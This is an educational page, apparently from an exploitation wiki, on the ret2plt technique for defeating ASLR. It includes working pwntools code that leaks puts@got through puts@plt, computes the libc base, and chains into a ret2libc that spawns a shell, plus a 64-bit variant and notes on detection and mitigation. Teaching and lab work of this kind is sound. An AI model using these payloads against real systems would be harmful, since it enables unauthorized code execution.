# ret2plt ASLR Bypass (GOT/PLT leak)

> Call a known PLT stub (e.g. `puts@plt`) with the GOT entry of a libc function as its argument to print that function's live address, defeating library ASLR before a second-stage ret2libc.

## Mechanism

!!! note "Why it works"
    ASLR randomizes the libc base on every run, so you cannot hardcode
    `system`'s address. But ASLR is *information hiding*, not isolation:
    the real address still exists in process memory — specifically in the
    **GOT (Global Offset Table)**, where lazy binding caches each
    resolved libc symbol. The trick is to make the program *read out* one
    GOT entry for you.

    The invariant rests on two facts. First, in a **no-PIE** binary the
    `.plt` and `.got.plt` live at fixed addresses, so `puts@plt` and
    `puts@got` are constants you read from the ELF. Second, the PLT stub
    is just a normal call target: `puts@plt(arg)` prints the string at
    `arg`. Point `arg` at `puts@got` — a pointer-sized cell holding the
    *runtime* address of libc's `puts` — and `puts` faithfully prints
    those raw bytes. Subtract the known static offset `libc.sym['puts']`
    and you have the libc base. ASLR is bypassed not by guessing but by
    asking the program to leak one constant it already holds.

    This is a *two-stage* exploit: leak, then return to `main` to reuse
    the same overflow for the actual [ret2libc](ret2libc.md).

## Walkthrough

!!! warning "Lab only"
    Use a vulnerable binary you own. The classic target is **no-PIE,
    NX-on, Partial RELRO, ASLR-on** — PIE would also randomize `.plt`
    addresses and require a separate binary-base leak.

**1. Triage:**

```text
$ checksec --file=./vuln
Arch:     i386-32-little
RELRO:    Partial RELRO        <- GOT writable, but we only READ it here
NX:       NX enabled
PIE:      No PIE                <- .plt / .got are at fixed addresses
```

**2. Stage one — leak `puts@got` via `puts@plt`,** then return into
`main` so the overflow is reachable a second time:

```python
from pwn import *

elf = ELF('./vuln')
p   = process('./vuln')

offset = 112                       # found via cyclic pattern

payload  = b'A' * offset
payload += flat(
    elf.plt['puts'],               # call puts@plt(...)
    elf.sym['main'],               # ...and return to main afterward
    elf.got['puts'],               # arg1 = &puts@got  -> prints libc puts addr
)
p.sendline(payload)

leak = u32(p.recv(4))              # 32-bit; use u64(p.recv(6).ljust(8,b'\0')) on x64
log.success(f'puts@libc = {leak:#x}')
```

**3. Resolve the libc base** from the leak and the known symbol offset:

```python
libc = elf.libc                    # or ELF('/path/to/target/libc.so.6')
libc.address = leak - libc.sym['puts']
log.info(f'libc base = {libc.address:#x}')
```

**4. Stage two — ret2libc** using the now-known addresses (we are back in
`main`, so the same overflow fires again):

```python
binsh = next(libc.search(b'/bin/sh\x00'))

payload  = b'A' * offset
payload += flat(
    libc.sym['system'],
    0x0,                           # fake return address
    binsh,                         # arg1 = "/bin/sh"
)
p.sendline(payload)
p.interactive()                    # => shell
```

??? example "Why a 64-bit version needs a `pop rdi` gadget"
    On x86-64 the first argument goes in `rdi`, not on the stack, so the
    leak stage becomes:
    ```python
    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
    payload  = b'A' * offset
    payload += flat(
        pop_rdi, elf.got['puts'],   # rdi = &puts@got
        elf.plt['puts'],            # puts(rdi)
        elf.sym['main'],            # return to main
    )
    ```
    The leak/compute/ret2libc structure is otherwise identical. The
    `pop rdi; ret` gadget is the same building block used by plain
    [ret2libc](ret2libc.md) on 64-bit.

## Detection

- Two near-identical overflow inputs in one session, the first ending in
  `puts@plt -> main`, is a recognizable leak-then-pivot signature.
- The leaked bytes are a raw libc pointer in program output — anomalous
  for a function that normally prints text.

## Mitigation

- **Full RELRO** does not stop this read (it only makes the GOT
  read-only against *writes*), but **PIE** does help: it randomizes the
  binary base so `puts@plt`/`puts@got` are no longer constants, forcing
  an additional binary-leak step. See
  [address-space-layout-randomization](../mitigation/address-space-layout-randomization.md).
- Eliminate the underlying [stack-buffer-overflow](stack-buffer-overflow.md);
  a [stack-canary](stack-buffer-overflow.md) kills the overflow before the
  chain executes.

## References

- [ir0nstone — Bypassing ASLR with ret2plt](https://ir0nstone.gitbook.io/notes/)
- [pwntools docs — ROP / GOT and PLT](https://docs.pwntools.com/en/stable/rop/rop.html)
